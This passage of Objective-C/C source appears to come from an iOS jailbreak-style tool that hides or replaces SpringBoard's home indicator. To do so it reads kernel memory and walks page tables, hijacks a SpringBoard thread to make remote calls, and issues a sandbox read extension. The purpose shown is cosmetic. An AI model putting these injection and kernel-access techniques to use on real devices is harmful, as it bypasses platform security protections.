// NSArray/UIView layouts are self-calibrated at runtime in our own process
// (same iOS build), so no hard-coded userland offsets.
// bufOff: offset of element-buffer pointer; inlineOff: offset of inline
// element storage (__NSArrayI keeps elements inside the object itself, no
// buffer pointer -- that is why baitiao-4 calibration found countOff=8 but
// bufOff=-1).  Exactly one of the two is >= 0 for a usable layout.
typedef struct { uint64_t cls; int countOff; int bufOff; int inlineOff; }
    bt_arr_layout;
static bt_arr_layout g_btArr[8];
static int g_btArrN;
static int g_btSubviewsOff = -1;
// page-translation cache: page VA -> physmap VA
#define BT_PCACHE 512
static uint64_t g_btPCachePage[BT_PCACHE], g_btPCachePhys[BT_PCACHE];

static uint64_t bt_xlate(rc_pmb_ctx *c, uint64_t va)
{
    uint64_t page = va & ~0x3fffULL;
    unsigned slot = (unsigned)((page >> 14) & (BT_PCACHE - 1));
    if (g_btPCachePage[slot] == page && g_btPCachePhys[slot])
        return g_btPCachePhys[slot] + (va & 0x3fffULL);
    // quiet page-table walk (rc_pmb_walk logs every level; too chatty here)
    uint64_t tte = kread64(c->pmap);
    if (!rc_pmb_in_physmap(tte, c->pbase, c->pend)) return 0;
    static const int shifts[3] = { 36, 25, 14 };
    uint64_t table = tte;
    for (int lvl = 0; lvl < 3; lvl++) {
        uint64_t ea = table + ((va >> shifts[lvl]) & 0x7ffULL) * 8;
        if (!rc_pmb_in_physmap(ea, c->pbase, c->pend)) return 0;
        uint64_t e = kread64(ea);
        uint64_t fpa = e & 0x0000fffffffff000ULL;
        unsigned t = (unsigned)(e & 3);
        if (lvl < 2 && (e & 1) && t == 1) {
            uint64_t offmask = (lvl == 0) ? ((1ULL << 36) - 1)
                                          : ((1ULL << 25) - 1);
            uint64_t phys = ((fpa & ~offmask) | (va & offmask)) + c->delta;
            if (!rc_pmb_in_physmap(phys, c->pbase, c->pend)) return 0;
            return phys;
        }
        if (lvl == 2 && t == 3) {
            uint64_t phys = fpa + c->delta + (va & 0x3fffULL);
            if (!rc_pmb_in_physmap(phys, c->pbase, c->pend)) return 0;
            g_btPCachePage[slot] = page;
            g_btPCachePhys[slot] = fpa + c->delta;
            return phys;
        }
        if (!(e & 1) || t != 3) return 0;
        table = fpa + c->delta;
        if (!rc_pmb_in_physmap(table, c->pbase, c->pend)) return 0;
    }
    return 0;
}

static int bt_pread(rc_pmb_ctx *c, uint64_t va, void *buf, size_t len)
{
    uint8_t *out = (uint8_t *)buf;
    while (len) {
        size_t chunk = 0x4000 - (size_t)(va & 0x3fffULL);
        if (chunk > len) chunk = len;
        uint64_t phys = bt_xlate(c, va);
        if (!phys) return -1;
        if (kreadbuf(phys, out, chunk) != 0) return -2;
        out += chunk; va += chunk; len -= chunk;
    }
    return 0;
}
static uint64_t bt_pread64(rc_pmb_ctx *c, uint64_t va)
{
    uint64_t v = 0;
    return bt_pread(c, va, &v, 8) == 0 ? v : 0;
}
static BOOL bt_ptr_ok(uint64_t p)
{
    return p >= 0x100000000ULL && p < 0x8000000000ULL && !(p & 7);
}
static uint64_t bt_isa(rc_pmb_ctx *c, uint64_t obj)
{
    if (!bt_ptr_ok(obj)) return 0;
    return bt_pread64(c, obj) & 0x00007ffffffffff8ULL;
}
static BOOL bt_is_kind(rc_pmb_ctx *c, uint64_t obj, uint64_t target)
{
    uint64_t cls = bt_isa(c, obj);
    for (int i = 0; i < 24 && cls; i++) {
        if (cls == target) return YES;
        cls = bt_pread64(c, cls + 8) & 0x00007ffffffffff8ULL;
    }
    return NO;
}

// Safe local read for calibration candidates: never dereference a guessed
// pointer directly (baitiao-4 died doing that on the NSMutableArray pass).
extern kern_return_t vm_read_overwrite(vm_map_t, vm_address_t, vm_size_t,
                                       vm_address_t, vm_size_t *);
static BOOL bt_local_read(uint64_t va, void *out, size_t len)
{
    vm_size_t got = 0;
    return vm_read_overwrite(mach_task_self(), (vm_address_t)va, len,
                             (vm_address_t)out, &got) == KERN_SUCCESS &&
           got == len;
}

// Calibrate one NSArray flavour from a local instance with known contents.
static void bt_calibrate_array(const char *what, id arr, id s0, id s1, id s2)
{
    if (g_btArrN >= 8 || !arr) return;
    uint64_t *mem = (uint64_t *)(__bridge void *)arr;
    uint64_t want[3] = { (uint64_t)(__bridge void *)s0,
                         (uint64_t)(__bridge void *)s1,
                         (uint64_t)(__bridge void *)s2 };
    bt_arr_layout lay = { mem[0] & 0x00007ffffffffff8ULL, -1, -1, -1 };
    // dump candidate qwords first so a failure log shows what was scanned
    NSLog(@"[rc] baitiao: arr scan %s cls=%#llx q=%#llx %#llx %#llx %#llx "
          "%#llx %#llx %#llx %#llx", what, lay.cls,
          mem[1], mem[2], mem[3], mem[4], mem[5], mem[6], mem[7], mem[8]);
    for (int off = 8; off <= 0x40; off += 8) {
        uint64_t v = mem[off / 8];
        if (v == 3 && lay.countOff < 0) lay.countOff = off;
        // inline storage: elements sit inside the object at this offset
        if (lay.inlineOff < 0 && v == want[0] &&
            mem[off / 8 + 1] == want[1] && mem[off / 8 + 2] == want[2])
            lay.inlineOff = off;
        // buffer pointer: verify contents via safe read, not dereference
        if (lay.bufOff < 0 && bt_ptr_ok(v) && v != want[0]) {
            uint64_t buf[3] = { 0, 0, 0 };
            if (bt_local_read(v, buf, sizeof(buf)) &&
                buf[0] == want[0] && buf[1] == want[1] && buf[2] == want[2])
                lay.bufOff = off;
        }
    }
    NSLog(@"[rc] baitiao: arr layout %s cls=%#llx countOff=%d bufOff=%d "
          "inlineOff=%d", what, lay.cls, lay.countOff, lay.bufOff,
          lay.inlineOff);
    if (lay.bufOff >= 0 || lay.inlineOff >= 0) {
        for (int i = 0; i < g_btArrN; i++)
            if (g_btArr[i].cls == lay.cls) return;  // already known
        g_btArr[g_btArrN++] = lay;
    }
}

// baitiao-8: does the local object at `arr` look like an NSArray whose
// first nwant elements are exactly want[]?  Uses the calibrated layouts
// and safe reads only, so a guessed pointer is never dereferenced.
static BOOL bt_local_arr_has(uint64_t arr, uint64_t *want, int nwant)
{
    if (!bt_ptr_ok(arr)) return NO;
    uint64_t isa = 0;
    if (!bt_local_read(arr, &isa, 8)) return NO;
    isa &= 0x00007ffffffffff8ULL;
    for (int i = 0; i < g_btArrN; i++) {
        if (g_btArr[i].cls != isa) continue;
        uint64_t buf = 0;
        if (g_btArr[i].inlineOff >= 0) {
            buf = arr + g_btArr[i].inlineOff;
        } else if (!bt_local_read(arr + g_btArr[i].bufOff, &buf, 8) ||
                   !bt_ptr_ok(buf)) {
            continue;
        }
        if (g_btArr[i].countOff >= 0) {
            uint64_t cnt = 0;
            if (!bt_local_read(arr + g_btArr[i].countOff, &cnt, 8) ||
                cnt < (uint64_t)nwant || cnt > 8192)
                continue;
        }
        uint64_t elems[4] = { 0, 0, 0, 0 };
        if (!bt_local_read(buf, elems, nwant * 8)) continue;
        BOOL ok = YES;
        for (int j = 0; j < nwant; j++)
            if (elems[j] != want[j]) { ok = NO; break; }
        if (ok) return YES;
    }
    return NO;
}

static BOOL bt_calibrate(void)
{
    if (g_btArrN && g_btSubviewsOff >= 0) return YES;
    id s0 = [NSObject new], s1 = [NSObject new], s2 = [NSObject new];
    bt_calibrate_array("literal", @[s0, s1, s2], s0, s1, s2);
    bt_calibrate_array("mutable",
                       [NSMutableArray arrayWithObjects:s0, s1, s2, nil],
                       s0, s1, s2);
    bt_calibrate_array("copy",
                       [[NSMutableArray arrayWithObjects:s0, s1, s2, nil]
                           copy], s0, s1, s2);
    NSMutableArray *grown = [NSMutableArray array];
    [grown addObjectsFromArray:@[s0, s1, s2]];
    bt_calibrate_array("grown", grown, s0, s1, s2);
    // UIView subviews storage offset (local class, same layout in
    // SpringBoard).  baitiao-7 looked up the "_subviews" ivar by name and
    // got subviewsOff=-1 on device (iOS 27.0/24A435: renamed or no longer
    // exposed), aborting before the search.  baitiao-8: dump every ivar
    // of UIView + superclasses for the log, then measure the offset
    // empirically on a real local UIView, which does not care what the
    // ivar is called.
    Class uv = objc_getClass("UIView");
    int ivarOff = -1;
    for (Class k = uv; k; k = class_getSuperclass(k)) {
        unsigned n = 0;
        Ivar *ivs = class_copyIvarList(k, &n);
        for (unsigned i = 0; i < n; i++) {
            const char *nm = ivar_getName(ivs[i]);
            int off = (int)ivar_getOffset(ivs[i]);
            NSLog(@"[rc] baitiao: ivar %s.%s off=%d",
                  class_getName(k), nm ?: "(null)", off);
            if (nm && (strstr(nm, "subview") || strstr(nm, "Subview")))
                ivarOff = off;
        }
        if (ivs) free(ivs);
        if (k == objc_getClass("NSObject")) break;
    }
    int empiricalOff = -1;
    if (uv && g_btArrN > 0) {
        UIView *parent = [[UIView alloc]
            initWithFrame:CGRectMake(0, 0, 100, 100)];
        UIView *c0 = [[UIView alloc] initWithFrame:CGRectMake(0, 0, 10, 10)];
        UIView *c1 = [[UIView alloc] initWithFrame:CGRectMake(0, 0, 10, 10)];
        UIView *c2 = [[UIView alloc] initWithFrame:CGRectMake(0, 0, 10, 10)];
        [parent addSubview:c0];
        [parent addSubview:c1];
        uint64_t want2[2] = { (uint64_t)(__bridge void *)c0,
                              (uint64_t)(__bridge void *)c1 };
        uint64_t want3[3] = { want2[0], want2[1],
                              (uint64_t)(__bridge void *)c2 };
        size_t inst = class_getInstanceSize(uv);
        if (inst > 0x1000) inst = 0x1000;
        int cand[16], ncand = 0;
        for (size_t off = 8; off + 8 <= inst && ncand < 16; off += 8) {
            uint64_t v = 0;
            if (!bt_local_read((uint64_t)(__bridge void *)parent + off,
                               &v, 8))
                continue;
            if (bt_local_arr_has(v, want2, 2)) cand[ncand++] = (int)off;
        }
        NSLog(@"[rc] baitiao: subviews empirical inst=%zu cand=%d "
              "first=%d ivarOff=%d",
              inst, ncand, ncand ? cand[0] : -1, ivarOff);
        // Verify: adding a third child must show up in the same storage.
        [parent addSubview:c2];
        for (int i = 0; i < ncand && empiricalOff < 0; i++) {
            uint64_t v = 0;
            if (bt_local_read((uint64_t)(__bridge void *)parent + cand[i],
                              &v, 8) &&
                bt_local_arr_has(v, want3, 3))
                empiricalOff = cand[i];
        }
        NSLog(@"[rc] baitiao: subviews empirical verified off=%d",
              empiricalOff);
        // Keep the probe views alive until the scan above is done.
        if (!parent || !c0 || !c1 || !c2) empiricalOff = -1;
    }
    g_btSubviewsOff = empiricalOff >= 0 ? empiricalOff : ivarOff;
    NSLog(@"[rc] baitiao: calibrate arrLayouts=%d subviewsOff=%d",
          g_btArrN, g_btSubviewsOff);
    return g_btArrN > 0 && g_btSubviewsOff >= 0;
}

// Read NSArray elements from SpringBoard memory. Returns count or -1.
static int bt_array_elems(rc_pmb_ctx *c, uint64_t arr, uint64_t *out,
                          int max)
{
    if (!bt_ptr_ok(arr)) return -1;
    uint64_t isa = bt_isa(c, arr);
    for (int pass = 0; pass < 2; pass++) {
        for (int i = 0; i < g_btArrN; i++) {
            if (pass == 0 && g_btArr[i].cls != isa) continue;
            uint64_t buf = g_btArr[i].inlineOff >= 0
                ? arr + g_btArr[i].inlineOff
                : bt_pread64(c, arr + g_btArr[i].bufOff);
            uint64_t cnt = g_btArr[i].countOff >= 0
                ? bt_pread64(c, arr + g_btArr[i].countOff) : 0;
            if (!bt_ptr_ok(buf) || cnt > 8192) continue;
            int n = (int)(cnt < (uint64_t)max ? cnt : (uint64_t)max);
            if (n && bt_pread(c, buf, out, n * 8) != 0) continue;
            BOOL ok = YES;
            for (int j = 0; j < n; j++)
                if (!bt_ptr_ok(out[j])) { ok = NO; break; }
            if (ok) return (int)cnt;
        }
    }
    return -1;
}

static int bt_subviews(rc_pmb_ctx *c, uint64_t view, uint64_t *out, int max)
{
    if (g_btSubviewsOff < 0) return -1;
    uint64_t subs = bt_pread64(c, view + g_btSubviewsOff);
    if (!subs) return 0;
    return bt_array_elems(c, subs, out, max);
}

// ===========================================================================
// BaitiaoHelper （白条助手）: hide / restore / corn-ify the home indicator.
//
// The pill is SBHomeGrabberView (wrapping MTLumaDodgePillView) living in
// SpringBoard, so this reuses the same KRW + RemoteCall session as the snow
// path: walk SpringBoard's windows/subviews remotely, find every
// SBHomeGrabberView by runtime class lookup (objc_getClass in the target,
// no hard-coded userland offsets), and setHidden: + layer opacity.
// State lives in the SpringBoard process, so lock/unlock does not need a
// re-apply; only a respring/reboot does.
// action 0 = hide, 1 = restore, 2 = replace with a corn cob （玉米条）:
// the grabber stays visible, a tagged UIImageView with the transparent
// cornbar.png is centered on it (covering the pill), and hide/restore
// remove that tagged view again. The PNG reaches SpringBoard the same
// way the snowflake does: Documents copy + sandbox read extension.
// ===========================================================================
int rc_run_baitiao(int action)
{
    NSLog(@"[rc] BUILD baitiao-8-corn %s %s (%s)", __DATE__, __TIME__,
          action == 0 ? "hide" : action == 2 ? "corn" : "restore");
    {
        NSString *ver = [NSString stringWithFormat:@"baitiao-8-corn %s %s\n",
                                                   __DATE__, __TIME__];
        [[ver dataUsingEncoding:NSUTF8StringEncoding]
            writeToFile:[NSHomeDirectory()
                stringByAppendingPathComponent:@"Documents/baitiao-ver.txt"]
             atomically:YES];
    }
    jbinfo_initialize_boot_constants();
    uint64_t proc = rc_cached_sb_proc();
    BOOL fromCache = proc != 0;
    if (!proc) proc = rc_proc_by_name("SpringBoard");
    if (!proc) { NSLog(@"[rc] baitiao: SpringBoard not found"); return -1; }
    uint64_t task = 0, thread = 0, tro = 0;
    uint32_t pid = 0;
    int nthreads = 0;
    for (int attempt = 0; attempt < 2; attempt++) {
        task = proc_task(proc);
        pid = rc32_safe(proc +
            (koffsetof(proc, pid) ? koffsetof(proc, pid) : 0x60));
        uint64_t threads[16];
        nthreads = rc_task_threads2(task, threads, 16);
        thread = nthreads > 0 ? threads[0] : 0;
        tro = thread ? rc_tro_of(thread) : 0;
        NSLog(@"[rc] baitiao: proc=%#llx task=%#llx pid=%u threads=%d tro=%#llx",
              proc, task, pid, nthreads, tro);
        if (nthreads >= 1 && tro) {
            rc_store_sb_proc(proc, (int32_t)pid);
            break;
        }
        if (!fromCache) break;
        [[NSFileManager defaultManager] removeItemAtPath:rc_sb_cache_path()
                                                   error:NULL];
        fromCache = NO;
        proc = rc_proc_by_name("SpringBoard");
        if (!proc) return -1;
    }
    if (nthreads < 1 || !tro) return -1;

    // baitiao-7 hard preflight (v6 panicked after install patch on a
    // fresh boot where SpringBoard was pid=37): never install/patch
    // unless the target is provably the live SpringBoard.  A low pid
    // alone is NOT wrong after reboot, so identity is proven by
    // p_comm re-read + live kern.proc.all pid match, not pid range.
    {
        int commOk = rc_proc_comm_check(proc, "SpringBoard");
        int32_t livePid = rc_live_pid_by_name("SpringBoard");
        NSLog(@"[rc] baitiao: preflight commOk=%d pid=%u livePid=%d threads=%d taskOk=%d",
              commOk, pid, livePid, nthreads, rc_kptr_ok(task));
        if (commOk != 1 || pid <= 1 || nthreads < 4 || !rc_kptr_ok(task) ||
            (livePid > 0 && livePid != (int32_t)pid)) {
            NSLog(@"[rc] baitiao: preflight FAILED, aborting before install (no patch)");
            return -1;
        }
    }

    // baitiao-6: resolve remote-call targets from their owning system
    // libraries, not RTLD_DEFAULT.  In baitiao-5 dlsym(RTLD_DEFAULT,
    // "malloc") returned 0x186798c18 (vs 0x191fd0c18 in v2-v4) -- a
    // different image's malloc that faults when executed in SpringBoard,
    // killing the session before corn consume.  Calibration runs later
    // (after windows) and was not the cause.
    void *sysLib = dlopen("/usr/lib/libSystem.B.dylib", RTLD_NOW);
    void *objcLib = dlopen("/usr/lib/libobjc.A.dylib", RTLD_NOW);
    void *cgLib = dlopen("/System/Library/Frameworks/CoreGraphics.framework/CoreGraphics", RTLD_NOW);
    #define BT_SYM(lib, name) ((uint64_t)(uintptr_t)((lib) ? dlsym((lib), (name)) : NULL) ?: \
                               (uint64_t)(uintptr_t)dlsym(RTLD_DEFAULT, (name)))
    uint64_t setjmpFn = BT_SYM(sysLib, "setjmp");
    if (!setjmpFn) setjmpFn = BT_SYM(sysLib, "_setjmp");
    uint64_t mallocFn = BT_SYM(sysLib, "malloc");
    uint64_t memsetFn = BT_SYM(sysLib, "memset");
    uint64_t strtofFn = BT_SYM(sysLib, "strtof");
    uint64_t objcGetClassFn = BT_SYM(objcLib, "objc_getClass");
    g_rcMsgSend = BT_SYM(objcLib, "objc_msgSend");
    uint64_t lroundFn = BT_SYM(sysLib, "lround");
    uint64_t rectWGetFn = BT_SYM(cgLib, "CGRectGetWidth");
    uint64_t rectHGetFn = BT_SYM(cgLib, "CGRectGetHeight");
    NSLog(@"[rc] baitiao: sym malloc=%#llx memset=%#llx msgSend=%#llx setjmp=%#llx",
          mallocFn, memsetFn, g_rcMsgSend, setjmpFn);
    // baitiao-7: shared-cache addresses legitimately drift per boot
    // (v2-v4 malloc 0x191fd0c18 on slide 0x29b30000 boot; v6
    // 0x19683cc18 after reboot) -- the cache slide is system-wide, so
    // own-process addresses stay valid in SpringBoard.  What must not
    // drift is the owning image: verify via dladdr and abort otherwise.
    {
        Dl_info mi = {0}, oi = {0};
        int mok = mallocFn && dladdr((void *)(uintptr_t)mallocFn, &mi) &&
                  mi.dli_fname &&
                  (strstr(mi.dli_fname, "libSystem") ||
                   strstr(mi.dli_fname, "libsystem_"));
        int ook = g_rcMsgSend && dladdr((void *)(uintptr_t)g_rcMsgSend, &oi) &&
                  oi.dli_fname && strstr(oi.dli_fname, "libobjc");
        NSLog(@"[rc] baitiao: symimg malloc=%s msgSend=%s",
              mi.dli_fname ?: "(null)", oi.dli_fname ?: "(null)");
        if (!mok || !ook) {
            NSLog(@"[rc] baitiao: symbol image check FAILED, aborting before install");
            return -1;
        }
    }
    uint64_t sbConsumeFn = (uint64_t)(uintptr_t)dlsym(RTLD_DEFAULT,
                                            "sandbox_extension_consume");
    void *sbLib = dlopen("/usr/lib/libsystem_sandbox.dylib", RTLD_NOW);
    if (!sbConsumeFn && sbLib)
        sbConsumeFn = (uint64_t)(uintptr_t)dlsym(sbLib,
                                            "sandbox_extension_consume");
    typedef const char *(*bt_issue_t)(const char *, const char *, uint32_t);
    bt_issue_t issueFn = (bt_issue_t)dlsym(RTLD_DEFAULT,
                                           "sandbox_extension_issue_file");
    if (!issueFn && sbLib)
        issueFn = (bt_issue_t)dlsym(sbLib, "sandbox_extension_issue_file");
    if (!g_rcMsgSend || !setjmpFn || !mallocFn || !memsetFn || !strtofFn ||
        !objcGetClassFn) {
        NSLog(@"[rc] baitiao: missing symbol");
        return -1;
    }

    // Corn mode: stage cornbar.png in Documents and issue SpringBoard a
    // sandbox read extension for it (same transport as the snowflake).
    NSString *cornPath = nil;
    char cornToken[640];
    cornToken[0] = 0;
    if (action == 2) {
        if (!sbConsumeFn || !issueFn) {
            NSLog(@"[rc] baitiao: missing sandbox extension symbols");
            return -1;
        }
        NSString *bundled = [[NSBundle mainBundle] pathForResource:@"cornbar"
                                                            ofType:@"png"];
        NSData *png = bundled ? [NSData dataWithContentsOfFile:bundled] : nil;
        if (!png.length) {
            NSLog(@"[rc] baitiao: cornbar.png missing from app bundle");
            return -1;
        }
        cornPath = [NSHomeDirectory()
            stringByAppendingPathComponent:@"Documents/cornbar.png"];
        if (![png writeToFile:cornPath atomically:YES]) {
            NSLog(@"[rc] baitiao: cornbar.png write failed");
            return -1;
        }
        const char *tok = issueFn("com.apple.app-sandbox.read",
                                  cornPath.fileSystemRepresentation, 0);
        if (tok) snprintf(cornToken, sizeof(cornToken), "%s", tok);
        NSLog(@"[rc] baitiao: corn token len=%zu png=%lu",
              strlen(cornToken), (unsigned long)png.length);
        if (!cornToken[0]) return -1;
    }

    rc_session s;
    if (!rc_session_start(&s, thread, tro, task)) {
        NSLog(@"[rc] baitiao: session start failed");
        return -1;
    }
    int rc = -1;
    int found = 0;
    int visited = 0;
    int cornInstalled = 0;
    uint64_t cornImg = 0;
    uint64_t ivCls = 0;
    uint64_t valCls = 0;

    // planted strings / scratch in SpringBoard
    char tbl[1024];
    memset(tbl, 0, sizeof(tbl));
    size_t cur = 0;
    size_t offGrabber = cur; strcpy(tbl + cur, "SBHomeGrabberView");
    cur += sizeof("SBHomeGrabberView");
    size_t offPill = cur; strcpy(tbl + cur, "MTLumaDodgePillView");
    cur += sizeof("MTLumaDodgePillView");
    size_t offZero = cur; strcpy(tbl + cur, "0.0"); cur += sizeof("0.0");
    size_t offOne = cur; strcpy(tbl + cur, "1.0"); cur += sizeof("1.0");
    size_t offRectType = cur;
    strcpy(tbl + cur, "{CGRect={CGPoint=dd}{CGSize=dd}}");
    cur += sizeof("{CGRect={CGPoint=dd}{CGSize=dd}}");
    cur = (cur + 15) & ~(size_t)15;
    size_t offRect = cur;  cur += 0x40;
    size_t offPath = cur;  cur += 0xb0;
    size_t offToken = cur; cur += 0x160;
    if (cur > sizeof(tbl)) { NSLog(@"[rc] baitiao: table overflow"); goto out_sess; }
    uint64_t buf = 0;
    for (int try_ = 0; try_ < 2; try_++) {
        buf = rc_session_call(&s, mallocFn, (uint64_t[]){0x1000}, 1, 8000);
        NSLog(@"[rc] baitiao: remote malloc try=%d buf=%#llx", try_, buf);
        if (bt_ptr_ok(buf)) break;
        buf = 0;  // faulted call echoes arg (0x1000); do not continue
    }
    if (!buf) {
        NSLog(@"[rc] baitiao: remote malloc failed, aborting (no hang)");
        goto out_sess;
    }
    rc_session_call(&s, memsetFn, (uint64_t[]){buf, 0, 0x1000}, 3, 8000);
    sh_spill(&s, setjmpFn, buf, tbl, cur);

    // Corn mode: load the image inside SpringBoard before touching any
    // view, so a load failure leaves the pill exactly as it was.
    if (action == 2) {
        char pbuf[0xb0];
        memset(pbuf, 0, sizeof(pbuf));
        snprintf(pbuf, sizeof(pbuf), "%s",
                 cornPath.fileSystemRepresentation);
        sh_spill(&s, setjmpFn, buf + offPath, pbuf, strlen(pbuf) + 1);
        sh_spill(&s, setjmpFn, buf + offToken, cornToken,
                 strlen(cornToken) + 1);
        int64_t handle = -1;
        for (int try_ = 0; try_ < 2 && handle < 0; try_++) {
            handle = (int64_t)rc_session_call(&s, sbConsumeFn,
                (uint64_t[]){buf + offToken}, 1, 8000);
            NSLog(@"[rc] baitiao: corn consume try=%d handle=%lld",
                  try_, (long long)handle);
        }
        if (handle < 0) {
            NSLog(@"[rc] baitiao: corn consume failed, aborting (no hang)");
            goto out_sess;
        }
        uint64_t strCls = rc_nsclass("NSString");
        uint64_t imgCls = rc_nsclass("UIImage");
        ivCls = rc_nsclass("UIImageView");
        valCls = rc_nsclass("NSValue");
        uint64_t pathStr = strCls ? rc_msg(&s, strCls,
            "stringWithUTF8String:", 1, buf + offPath, 0, 0, 0) : 0;
        uint64_t tmp = (imgCls && pathStr) ?
            rc_msg(&s, imgCls, "alloc", 0, 0, 0, 0, 0) : 0;
        cornImg = tmp ? rc_msg(&s, tmp, "initWithContentsOfFile:", 1,
                               pathStr, 0, 0, 0) : 0;
        NSLog(@"[rc] baitiao: corn img=%#llx ivCls=%#llx valCls=%#llx",
              cornImg, ivCls, valCls);
        if (!cornImg || !ivCls || !valCls) goto out_sess;
    }

    uint64_t grabberCls = rc_session_call(&s, objcGetClassFn,
        (uint64_t[]){buf + offGrabber}, 1, 8000);
    uint64_t pillCls = rc_session_call(&s, objcGetClassFn,
        (uint64_t[]){buf + offPill}, 1, 8000);
    NSLog(@"[rc] baitiao: SBHomeGrabberView=%#llx MTLumaDodgePillView=%#llx",
          grabberCls, pillCls);
    if (!grabberCls && !pillCls) goto out_sess;

    uint64_t appCls = rc_nsclass("UIApplication");
    uint64_t app = appCls ? rc_msg(&s, appCls, "sharedApplication",
                                   0, 0, 0, 0, 0) : 0;
    uint64_t wins = app ? rc_msg(&s, app, "windows", 0, 0, 0, 0, 0) : 0;
    NSLog(@"[rc] baitiao: app=%#llx windows=%#llx", app, wins);
    if (!wins) goto out_sess;
    // baitiao-4: physmap-local search (see helpers above).
    rc_pmb_ctx pmb;
    memset(g_btPCachePage, 0, sizeof(g_btPCachePage));
    memset(g_btPCachePhys, 0, sizeof(g_btPCachePhys));
    if (!bt_calibrate() || rc_pmb_ctx_init(&pmb, task) != 0) {
        NSLog(@"[rc] baitiao: physmap search unavailable, aborting");
        goto out_sess;
    }
    uint64_t winElems[64];
    int nwinsI = bt_array_elems(&pmb, wins, winElems, 64);
    NSLog(@"[rc] baitiao: physmap windows count=%d", nwinsI);
    if (nwinsI <= 0 || nwinsI > 64) goto out_sess;
    uint64_t nwins = (uint64_t)nwinsI;

    // Per-window shallow BFS: the grabber lives near the top of its own
    // small overlay window, while other windows (home screen etc.) have
    // huge trees. Each rc_msg costs ~0.5s on device, so probe each
    // window's root subview count, search smallest windows first, and cap
    // depth/visited per window. (baitiao-2 walked all windows interleaved
    // to depth 16 / 6000 visits and timed out before reaching it.)
    enum { BT_QUEUE_MAX = 8192, BT_VISIT_PER_WIN = 6000, BT_DEPTH_MAX = 14,
           BT_WIN_MAX = 64 };
    static uint64_t queueView[BT_QUEUE_MAX];
    static int queueDepth[BT_QUEUE_MAX];
    uint64_t winPtr[BT_WIN_MAX];
    uint64_t winSubs[BT_WIN_MAX];
    int nWin = 0;
    for (uint64_t i = 0; i < nwins && nWin < BT_WIN_MAX; i++) {
        uint64_t w = winElems[i];
        if (!w) continue;
        static uint64_t probeBuf[512];
        int nI = bt_subviews(&pmb, w, probeBuf, 512);
        uint64_t n = nI < 0 ? 9999 : (uint64_t)nI;
        winPtr[nWin] = w; winSubs[nWin] = n; nWin++;
        NSLog(@"[rc] baitiao: win %d ptr=%#llx rootSubs=%llu",
              nWin - 1, w, (unsigned long long)n);
    }
    // insertion sort by root subview count, smallest first
    for (int i = 1; i < nWin; i++) {
        uint64_t wp = winPtr[i], wn = winSubs[i];
        int j = i - 1;
        while (j >= 0 && winSubs[j] > wn) {
            winPtr[j + 1] = winPtr[j]; winSubs[j + 1] = winSubs[j]; j--;
        }
        winPtr[j + 1] = wp; winSubs[j + 1] = wn;
    }
    double sliceStart = rc_mono_now();
    for (int wi = 0; wi < nWin; wi++) {
        int qHead = 0, qTail = 0, winVisited = 0, winFound = 0;
        queueView[qTail] = winPtr[wi]; queueDepth[qTail] = 0; qTail++;
        while (qHead < qTail && winVisited < BT_VISIT_PER_WIN) {
            uint64_t view = queueView[qHead];
            int depth = queueDepth[qHead];
            qHead++;
            visited++; winVisited++;
            if ((visited & 31) == 0 && rc_mono_now() - sliceStart > 12.0) {
                if (!rc_pause_slice(&s)) {
                    NSLog(@"[rc] baitiao: pause slice failed");
                    goto out_sess;
                }
                sliceStart = rc_mono_now();
            }
            BOOL isGrabber = grabberCls
                ? bt_is_kind(&pmb, view, grabberCls)
                : (pillCls && bt_is_kind(&pmb, view, pillCls));
            if (isGrabber) {
                // Drop any corn view from a previous apply first, whichever
                // action this is (tag 0xC04B = "corn" marker).
                uint64_t oldCorn = rc_msg(&s, view, "viewWithTag:", 1,
                                          0xC04B, 0, 0, 0);
                if (oldCorn && oldCorn != view) {
                    rc_msg(&s, oldCorn, "removeFromSuperview", 0, 0, 0, 0, 0);
                    NSLog(@"[rc] baitiao: removed old corn %#llx", oldCorn);
                }
                rc_msg(&s, view, "setHidden:", 1, action == 0 ? 1 : 0, 0, 0, 0);
                uint64_t layer = rc_msg(&s, view, "layer", 0, 0, 0, 0, 0);
                if (layer) {
                    rc_session_call(&s, strtofFn,
                        (uint64_t[]){buf + (action == 0 ? offZero : offOne), 0},
                        2, 8000);
                    rc_msg(&s, layer, "setOpacity:", 0, 0, 0, 0, 0);
                }
                if (action == 2 && cornImg) {
                    // Grabber bounds via the snow path's leftover-register
                    // trick: bounds leaves the CGRect in d0-d3, then
                    // CGRectGetWidth/Height + lround read it back.
                    int64_t gw = 134, gh = 5;
                    if (rectWGetFn && lroundFn) {
                        rc_msg(&s, view, "bounds", 0, 0, 0, 0, 0);
                        rc_session_call(&s, rectWGetFn, NULL, 0, 8000);
                        int64_t w = (int64_t)rc_session_call(&s, lroundFn,
                                                             NULL, 0, 8000);
                        if (w >= 40 && w <= 600) gw = w;
                    }
                    if (rectHGetFn && lroundFn) {
                        rc_msg(&s, view, "bounds", 0, 0, 0, 0, 0);
                        rc_session_call(&s, rectHGetFn, NULL, 0, 8000);
                        int64_t h = (int64_t)rc_session_call(&s, lroundFn,
                                                             NULL, 0, 8000);
                        if (h >= 1 && h <= 200) gh = h;
                    }
                    double cornW = gw * 1.4;
                    if (cornW < 150) cornW = 150;
                    if (cornW > 210) cornW = 210;
                    double cornH = cornW * 113.0 / 720.0;  // cornbar.png ratio
                    double rect[4] = { (gw - cornW) / 2.0, (gh - cornH) / 2.0,
                                       cornW, cornH };
                    sh_spill(&s, setjmpFn, buf + offRect, rect, sizeof(rect));
                    uint64_t iv = rc_msg(&s, ivCls, "alloc", 0, 0, 0, 0, 0);
                    iv = iv ? rc_msg(&s, iv, "initWithImage:", 1, cornImg,
                                     0, 0, 0) : 0;
                    if (iv) {
                        rc_msg(&s, iv, "setTag:", 1, 0xC04B, 0, 0, 0);
                        // UIViewContentModeScaleAspectFit = 1
                        rc_msg(&s, iv, "setContentMode:", 1, 1, 0, 0, 0);
                        rc_msg(&s, iv, "setUserInteractionEnabled:", 1, 0,
                               0, 0, 0);
                        // flexible L/R/T/B margins: stay centered on resize
                        rc_msg(&s, iv, "setAutoresizingMask:", 1, 45, 0, 0, 0);
                        uint64_t v = rc_session_call(&s, g_rcMsgSend,
                            (uint64_t[]){valCls,
                                rc_sell("valueWithBytes:objCType:"),
                                buf + offRect, buf + offRectType}, 4, 8000);
                        if (v) {
                            rc_session_call(&s, g_rcMsgSend, (uint64_t[]){
                                v, rc_sell("CGRectValue")}, 2, 8000);
                            rc_session_call(&s, g_rcMsgSend, (uint64_t[]){
                                iv, rc_sell("setFrame:")}, 2, 8000);
                        }
                        rc_msg(&s, view, "addSubview:", 1, iv, 0, 0, 0);
                        cornInstalled++;
